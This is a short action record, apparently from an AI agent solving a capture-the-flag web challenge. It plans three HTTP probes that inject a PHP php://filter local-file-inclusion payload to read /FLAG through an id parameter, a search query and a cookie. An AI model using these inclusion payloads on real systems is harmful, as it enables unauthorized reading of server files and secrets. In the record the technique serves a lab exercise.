# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"probe_about_search_cookie_vectors","next_movements":[{"id":"try_page_wrapper_bypass","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"about_id_param\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试 about.php?id=php://filter/convert.base64-encode/resource=/FLAG 看 about 页是否有独立包含逻辑\",\"depends_on\":[]},{\"call_id\":\"search_endpoint\",\"tool_name\":\"do_http_request\",\"call_intent\":\"尝试 /search.php?q=php://filter/convert.base64-encode/resource=/FLAG 利用首页搜索框可能存在的包含入口\",\"depends_on\":[]},{\"call_id\":\"cookie_id_inject\",\"tool_name\":\"do_http_request\",\"call_intent\":\"通过Cookie传递id=php://filter/... 测试代码是否读取COOKIE而非仅GET\",\"depends_on\":[]}]"}
```

